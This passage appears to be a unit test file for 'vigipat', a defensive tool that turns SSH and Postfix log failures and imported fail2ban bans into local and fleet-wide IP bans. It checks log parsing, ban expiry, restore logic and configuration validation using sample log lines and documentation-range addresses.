    """`vigipat events status` shows each machine's jails, local bans
    and fail2ban; a machine without jails `jails=-`.

    throws IoError: a file failed.
    throws ValueError: a bad batch.
    """
    d = temp_dir("jails")
    var e = engine(builtin_jails())
    e.hits["sshd"] = 42
    e.bans["203.0.113.9"] = LocalBan("203.0.113.9", "sshd", "brute_force", T0, T0 + 600.0)
    js = jails_state(e, "running, imported 1313", T0)
    store_batch(d, "bastion", batch("r1", 1, [], js), T0, 90.0)
    store_batch(d, "edge1", batch("r2", 1, [], JsonNull), T0, 90.0)
    lines = events_status(d, T0 + 60.0)
    assert lines[0].ends_with(
        "bans=on (3)  jails=7  local=1  fail2ban=running, imported 1313",
    ), lines[0]
    assert lines[1].ends_with("bans=on (3)  jails=-"), lines[1]
    drop(d)

def test_postfix():
    """Postfix's SASL failures; the rejections fail2ban's stock `postfix`
    filter counts (`mail_reject`; the cases checked against its
    failregex with Python's `re`: a 451 is not one); the clients whose
    name does not resolve (`postfix-illegaladdress`)."""
    var d = Decoder()
    lines = [
        "Dec 20 10:11:12 mail1 postfix/smtpd[811]: warning: unknown[203.0.113.9]: SASL LOGIN authentication failed: UGFzc3dvcmQ6",
        "Dec 20 10:11:13 mail1 postfix/submission/smtpd[812]: warning: mx.example.org[2001:db8::5]: SASL PLAIN authentication failed: authentication failure",
        "Dec 20 10:11:14 mail1 postfix/smtpd[813]: NOQUEUE: reject: RCPT from unknown[198.51.100.7]: 554 5.7.1 <x@example.com>: Relay access denied; from=<a@b.c> to=<x@example.com> proto=ESMTP helo=<x>",
        "Dec 20 10:11:15 mail1 postfix/smtpd[814]: NOQUEUE: reject: RCPT from unknown[198.51.100.8]: 550 5.1.1 <nobody@example.org>: Recipient address rejected: User unknown in virtual mailbox table; from=<a@b.c> to=<nobody@example.org> proto=ESMTP helo=<x>",
        "Dec 20 10:11:16 mail1 postfix/smtpd[815]: warning: Illegal address syntax from unknown[198.51.100.9] in RCPT command: <x@@y>",
        "Dec 20 10:11:17 mail1 postfix/smtpd[816]: connect from unknown[198.51.100.10]",
        "Dec 20 10:11:18 mail1 postfix/smtpd[817]: NOQUEUE: reject: RCPT from unknown[198.51.100.11]: 450 4.7.1 Client host rejected: cannot find your hostname, [198.51.100.11]; from=<a@b.c> to=<x@example.org> proto=ESMTP helo=<x>",
        "Dec 20 10:11:19 mail1 postfix/smtpd[818]: NOQUEUE: reject: EHLO from unknown[198.51.100.12]: 504 5.5.2 <localhost>: Helo command rejected: need fully-qualified hostname; proto=SMTP helo=<localhost>",
        "Dec 20 10:11:20 mail1 postfix/smtpd[819]: 4F1A2B3C: reject: RCPT from mail.example.org[198.51.100.13]: 450 4.1.8 <a@nowhere.invalid>: Sender address rejected: Domain not found; from=<a@nowhere.invalid>",
        "Dec 20 10:11:21 mail1 postfix/smtpd[820]: NOQUEUE: reject: RCPT from unknown[198.51.100.14]: 451 4.3.5 Server configuration error; from=<a@b.c>",
        "Dec 20 10:11:22 mail1 postfix/smtpd[821]: improper command pipelining after CONNECT from unknown[198.51.100.16]: \\r\\n",
        "Dec 20 10:11:23 mail1 postfix/smtpd[822]: warning: hostname mx.example.org does not resolve to address 198.51.100.17: Name or service not known",
        "Dec 20 10:11:24 mail1 postfix/smtpd[823]: warning: hostname mx6.example.org does not resolve to address 2001:db8::17",
        "Dec 20 10:11:25 mail1 postfix/smtpd[824]: warning: hostname mx.example.org does not resolve to address 198.51.100.18: Temporary failure in name resolution",
    ]
    var got: list[str] = []
    for l in lines:
        match d.syslog_event(parse_syslog(l, 1797800000.0, 0).unwrap()):
            case Some(e):
                got.append(f"{e.rule} {e.src} {e.detail}")
            case None:
                got.append("-")
    assert (
        got
        == ["mail_auth_fail 203.0.113.9 SASL LOGIN", "mail_auth_fail 2001:db8::5 SASL PLAIN", "mail_reject 198.51.100.7 relay access denied", "mail_reject 198.51.100.8 user unknown", "-", "-", "mail_reject 198.51.100.11 client host rejected", "mail_reject 198.51.100.12 need fully-qualified hostname", "mail_reject 198.51.100.13 domain not found", "-", "mail_reject 198.51.100.16 improper command pipelining", "mail_unresolved 198.51.100.17 ", "mail_unresolved 2001:db8::17 ", "mail_unresolved 198.51.100.18 "]
    ), " | ".join(got)

def fail_line(i: int) -> str:
    """An sshd failure of an outside address, this year.

    i: its second.
    returns: the line.
    """
    return f"2026-12-20T10:11:{i:02d}+00:00 web1 sshd[{100 + i}]: Failed password for root from 203.0.113.5 port 4242 ssh2\n"

def test_jail_round() throws IoError:
    """One read of the jails: three failures in the file ban their
    address at once, the next reads find nothing new.

    throws IoError: a file failed.
    """
    d = temp_dir("jails")
    auth = d + "/auth.log"
    write_file(auth, "").unwrap()
    sources = [Source("syslog", auth)]
    var e = engine(builtin_jails())
    var f = F2b("")
    var pos = initial_pos(sources, T0)
    ex = Exclusions()
    assert jail_round(e, f, pos, sources, ex, T0) == 0
    append(auth, fail_line(1) + fail_line(2))
    assert jail_round(e, f, pos, sources, ex, T0 + 2.0) == 0
    append(auth, fail_line(3))
    assert jail_round(e, f, pos, sources, ex, T0 + 4.0) == 1
    assert e.banned("203.0.113.5", T0 + 5.0) and e.bans["203.0.113.5"].jail == "sshd"
    assert jail_round(e, f, pos, sources, ex, T0 + 6.0) == 0
    drop(d)

def test_batch_carries_local_bans() throws IoError, ValueError:
    """A batch carries the local bans not sent, after the lines' events,
    and the jails' state; the bans' list kept ages with the time.

    throws IoError: a file failed.
    throws ValueError: a bad JSON.
    """
    d = temp_dir("jails")
    auth = d + "/auth.log"
    write_file(auth, "").unwrap()
    sources = [Source("syslog", auth)]
    var pos = initial_pos(sources, T0)
    pos.last_sent = T0
    var e = engine(builtin_jails())
    e.bans["203.0.113.9"] = LocalBan("203.0.113.9", "sshd", "brute_force", T0, T0 + 600.0)
    extra = e.to_report(10)
    body, _after = next_batch(
        sources,
        pos,
        T0 + 10.0,
        5.0,
        "on (1)",
        extra,
        jails_state(e, "absent", T0),
    )
    j = body.unwrap()
    evs = j.get("events").unwrap().as_list().unwrap()
    assert len(evs) == 1 and evs[0].get("rule").unwrap().as_str().unwrap() == "local_ban"
    assert evs[0].get("detail").unwrap().as_str().unwrap() == "brute_force 600"
    st = j.get("state").unwrap().get("jails").unwrap()
    assert st.get("local_bans").unwrap().as_int().unwrap() == 1
    # nothing to send, the heartbeat not due: no batch
    none_due, _a2 = next_batch(sources, pos, T0 + 10.0, 5.0, "on (1)", [], JsonNull)
    assert none_due.is_none()
    doc = json_loads("{\"enabled\": true, \"now\": 100.0}")
    assert aged(doc, 50.0).get("now").unwrap().as_float().unwrap() == 150.0
    drop(d)

def test_local_only_bans() throws IoError, ValueError:
    """`web-bad-request` bans on its machine only (`fleet = false`): its
    `local_ban` event says `local` and the server makes no fleet ban of
    it; a fail2ban web jail's imported ban stays local too, said or not
    (an agent before `local`), while sshd's and Postfix's imports become
    fleet bans; `[[jail]]` sets `fleet` and status classes.

    throws IoError: a file failed.
    throws ValueError: a bad configuration or batch.
    """
    var e = engine([jail("web-bad-request")])
    ex = Exclusions()
    var bs: list[LocalBan] = []
    for i in range(3):
        bs = e.feed(web_hit(access("/", 400)), T0 + float(i), ex)
    assert len(bs) == 1 and not bs[0].fleet
    ev = local_ban_event(bs[0])
    assert ev.detail == "scan 864000 local"
    assert not ban_report(ev).fleet
    assert not local_ban_of_json(local_ban_json(bs[0])).fleet
    assert f2b_fleet("sshd") and f2b_fleet("postfix-auth") and f2b_fleet("postfix-sasl")
    for n in [
        "nginx-bad-url",
        "nginx",
        "nginx-bad-request",
        "apache-auth",
        "web-probe",
        "botsearch",
    ]:
        assert not f2b_fleet(n), n
    # an imported web ban kept before `fleet`: local
    old = json_loads(
        "{\"addr\": \"198.51.100.7\", \"jail\": \"fail2ban:nginx-bad-url\", \"kind\": \"scan\", \"at\": 1.0, \"until\": 9.0, \"imported\": true, \"reported\": true}",
    )
    assert not local_ban_of_json(old).fleet
    d = temp_dir("jails")
    c = AttackConf()
    evs = [
        ev,
        local_ban(T0, "203.0.113.20", "fail2ban:nginx-bad-url", "scan", 2592000, true),
        local_ban(T0, "203.0.113.21", "fail2ban:nginx-bad-request", "scan", 600, true),
        local_ban(T0, "203.0.113.22", "fail2ban:sshd", "brute_force", 3600, true),
        local_ban(T0, "203.0.113.23", "fail2ban:postfix-auth", "scan", 3600, true),
        local_ban(T0, "203.0.113.24", "web-intrusion", "scan", 2592000, false),
    ]
    store_batch(d, "bastion", batch("r1", 1, evs, JsonNull), T0 + 5.0, 90.0)
    out, _s = attack_step(d, c, T0 + 10.0)
    assert len(out) == 0
    var got: list[str] = []
    for b in active_bans(load_bans(d), T0 + 20.0):
        got.append(b.addr)
    assert sorted(got) == ["203.0.113.22", "203.0.113.23", "203.0.113.24"], ", ".join(got)
    assert len(load_unbans(d, T0 + 20.0)) == 0
    drop(d)
    cf = parse_config(
        "[[jail]]\nname = \"web-bad-request\"\nfleet = true\n\n[[jail]]\nname = \"web-500\"\nstatuses = [\"5xx\", 403]\npath = \"^/app/\"\n",
        "server.toml",
    )
    var by: dict[str, Jail] = {}
    for j in jails_for("bastion", cf.jails):
        by[j.name] = j.clone()
    assert by["web-bad-request"].fleet and by["web-500"].statuses == [5, 403]
    assert jail_matches(
        by["web-500"],
        compiled(by["web-500"]),
        web_hit(access("/app/x", 502)),
        None,
        None,
    )
    assert jail_matches(
        by["web-500"],
        compiled(by["web-500"]),
        web_hit(access("/app/x", 403)),
        None,
        None,
    )
    assert not jail_matches(by["web-500"], compiled(by["web-500"]), web_hit(access("/app/x", 404)), None, None)
    back = jails_of_doc(JsonObject({"jails": JsonArray([jail_json(j) for j in builtin_jails()])}))
    assert not back[3].fleet and back[3].name == "web-bad-request" and back[1].fleet
    for bad in [
        "[[jail]]\nname = \"sshd\"\nfleet = \"no\"\n",
        "[[jail]]\nname = \"x\"\nstatuses = [\"4x\"]\n",
        "[[jail]]\nname = \"x\"\nstatuses = [\"6xx\"]\n",
    ]:
        var refused = false
        try:
            parse_config(bad, "server.toml")
        except ValueError:
            refused = true
        assert refused, bad

def test_web_bad_url_alias() throws ValueError:
    """A `[[jail]]` named `web-bad-url` changes `web-intrusion`.

    throws ValueError: a bad configuration.
    """
    c = parse_config("[[jail]]\nname = \"web-bad-url\"\nmaxretry = 2\n", "server.toml")
    js = jails_for("bastion", c.jails)
    assert len(js) == len(builtin_jails())
    var names: list[str] = [j.name for j in js]
    assert not ("web-bad-url" in names)
    for j in js:
        if j.name == "web-intrusion":
            assert j.maxretry == 2 and j.path != ""
    off = parse_config("[[jail]]\nname = \"web-bad-url\"\nenabled = false\n", "server.toml")
    assert not ("web-intrusion" in [j.name for j in jails_for("bastion", off.jails)])

def test_drop_imported_web_bans() throws IoError, ValueError:
    """At its start the server drops the fleet bans made of fail2ban's
    web jails, and only them; it lifts no local ban.

    throws IoError: a file failed.
    throws ValueError: a bad file.
    """
    d = temp_dir("jails")
    until = T0 + 86400.0
    var bans: list[Ban] = []
    for a, by, kind in [
        ("203.0.113.1", "jail fail2ban:nginx-bad-url", "scan"),
        ("203.0.113.2", "jail fail2ban:nginx", "scan"),
        ("203.0.113.3", "jail fail2ban:nginx-bad-request", "scan"),
        ("203.0.113.4", "jail fail2ban:sshd", "brute_force"),
        ("203.0.113.5", "jail fail2ban:postfix-auth", "scan"),
        ("203.0.113.6", "jail web-intrusion", "scan"),
        ("203.0.113.7", "rule scan", "scan"),
        ("203.0.113.8", "alice", "manual"),
    ]:
        bans.append(
            Ban(
                a,
                "banned on mail1 by its jail " + by.replace("jail ", ""),
                by,
                T0,
                T0,
                until,
                ["mail1"],
                kind,
            ),
        )
    save_bans(d, bans)
    assert drop_imported_web_bans(d) == 3
    var left: list[str] = [b.addr for b in load_bans(d)]
    assert left == ["203.0.113.4", "203.0.113.5", "203.0.113.6", "203.0.113.7", "203.0.113.8"]
    assert drop_imported_web_bans(d) == 0
    assert len(load_unbans(d, T0)) == 0
    drop(d)

def test_fail2ban_shutdown_unbans_nothing():
    """fail2ban's shutdown writes an `Unban` for every ban it holds: the
    imported bans stay, each until its own end."""
    var e = engine([jail("sshd")])
    var f = F2b("/usr/bin/fail2ban-client")
    f.bantimes["sshd"] = 86400.0
    f.bantimes["nginx-bad-url"] = 2592000.0
    ex = Exclusions()
    bans = [
        "2026-12-20 10:11:12,345 fail2ban.actions        [811]: NOTICE  [sshd] Ban 203.0.113.9",
        "2026-12-20 10:11:13,345 fail2ban.actions        [811]: NOTICE  [nginx-bad-url] Ban 198.51.100.7",
    ]
    var ls = [parse_f2b_log(l, 0).unwrap() for l in bans]
    now = ls[0].t + 5.0
    assert take_f2b(e, f, ls, now, ex) == 2
    shutdown = [
        "2026-12-20 11:00:00,001 fail2ban.server         [811]: INFO    Shutdown in progress...",
        "2026-12-20 11:00:00,002 fail2ban.server         [811]: INFO    Stopping all jails",
        "2026-12-20 11:00:00,010 fail2ban.actions        [811]: NOTICE  [sshd] Unban 203.0.113.9",
        "2026-12-20 11:00:00,011 fail2ban.actions        [811]: NOTICE  [nginx-bad-url] Unban 198.51.100.7",
        "2026-12-20 11:00:00,020 fail2ban.jail           [811]: INFO    Jail 'sshd' stopped",
        "2026-12-20 11:00:00,021 fail2ban.jail           [811]: INFO    Jail 'nginx-bad-url' stopped",
        "2026-12-20 11:00:00,030 fail2ban.server         [811]: INFO    Exiting Fail2ban",
    ]
    var xs: list[F2bLine] = []
    for l in shutdown:
        match parse_f2b_log(l, 0):
            case Some(x):
                xs.append(x)
            case None:
                pass
    assert len(xs) == 2 and xs[0].action == "unban"
    assert take_f2b(e, f, xs, now + 3000.0, ex) == 0
    assert e.banned("203.0.113.9", now + 3000.0) and e.banned("198.51.100.7", now + 3000.0)
    assert e.bans["203.0.113.9"].until == ls[0].t + 86400.0

def test_fail2ban_presence() throws IoError:
    """fail2ban runs when `fail2ban-client ping` answers `pong`; it is
    stopped when the client is there and does not answer; absent when
    the client is not installed (its socket file aside).

    throws IoError: a file failed.
    """
    d = temp_dir("jails")
    assert f2b_presence(F2b("")) == "absent"
    assert f2b_presence(F2b(d + "/fail2ban-client")) == "absent"
    up = d + "/up"
    write_file(
        up,
        "#!/bin/sh\n[ \"$1\" = ping ] && echo 'Server replied: pong' && exit 0\nexit 1\n",
    )?
    chmod(up, 0o755)?
    assert f2b_presence(F2b(up)) == "running"
    down = d + "/down"
    write_file(
        down,
        "#!/bin/sh\necho 'Failed to access socket path: /var/run/fail2ban/fail2ban.sock. Is fail2ban running?' >&2\nexit 255\n",
    )?
    chmod(down, 0o755)?
    assert f2b_presence(F2b(down)) == "stopped"
    drop(d)

def test_restore_imported_bans() throws IoError, ValueError:
    """The server rebuilds a machine's imported local bans still in force
    from the `local_ban` events it kept, at its first start only; the
    agent merges them once (the later end kept), as reported (no batch
    carries them again: no fleet ban, no alert), and the server drops
    the list once the agent names it.

    throws IoError: a file failed.
    throws ValueError: a bad configuration or batch.
    """
    d = temp_dir("jails")
    evs = [
        local_ban(T0, "203.0.113.30", "fail2ban:nginx-bad-url", "scan", 2592000, true),
        local_ban(T0, "203.0.113.31", "fail2ban:sshd", "brute_force", 864000, true),
        local_ban(T0 + 60.0, "203.0.113.31", "fail2ban:sshd", "brute_force", 3600, true),
        local_ban(T0, "203.0.113.32", "fail2ban:sshd", "brute_force", 60, true),
        local_ban(T0, "203.0.113.33", "sshd", "brute_force", 2592000, false),
    ]
    store_batch(d, "bastion", batch("r1", 1, evs, JsonNull), T0 + 5.0, 90.0)
    now = T0 + 600.0
    made = restore_once(d, now)
    assert made == [("bastion", 2)], f"{made}"
    assert len(restore_once(d, now)) == 0
    r = restore_for(d, "bastion", now, "")
    rb = r.get("bans").unwrap().as_list().unwrap()
    assert len(rb) == 2
    id = r.get("id").unwrap().as_str().unwrap()
    # the agent: a kept ban ending later stays as it is
    var e = engine(builtin_jails())
    e.bans["203.0.113.31"] = LocalBan(
        "203.0.113.31",
        "sshd",
        "brute_force",
        T0,
        T0 + 9.0e6,
        false,
        true,
    )
    ex = Exclusions()
    doc = JsonObject({"now": JsonFloat(now), "restore": r.clone()})
    assert e.take_restore(doc, now + 7.0, ex) == 1
    b = e.bans["203.0.113.30"]
    assert b.imported and b.reported and not b.fleet and b.jail == "fail2ban:nginx-bad-url"
    assert b.until == T0 + 2592000.0 + 7.0
    assert e.bans["203.0.113.31"].until == T0 + 9.0e6
    assert len(e.to_report(10)) == 0
    assert e.take_restore(doc, now + 8.0, ex) == 0
    save_local(d + "/agent", e)
    assert load_local(d + "/agent", now).restore_id == id
    # through the endpoint: carried until the agent names it
    c = parse_config("", "server.toml")
    token = add_token(d, "bastion")
    site = Site(d, c)
    var h: dict[str, str] = {"authorization": "Bearer " + token}
    g = json_loads(
        route(site, Request("GET", "/api/v1/bans", "", h.clone(), "", "HTTP/1.1"), "127.0.0.1").body,
    )
    assert g.get("restore").is_some()
    g2 = json_loads(
        route(site, Request("GET", "/api/v1/bans", "restored=" + id, h.clone(), "", "HTTP/1.1"), "127.0.0.1").body,
    )
    assert g2.get("restore").is_none() and not exists(restore_path(d, "bastion"))
    assert (
        g2.get("version").unwrap().as_str().unwrap()
        != g.get("version").unwrap().as_str().unwrap()
    )
    drop(d)
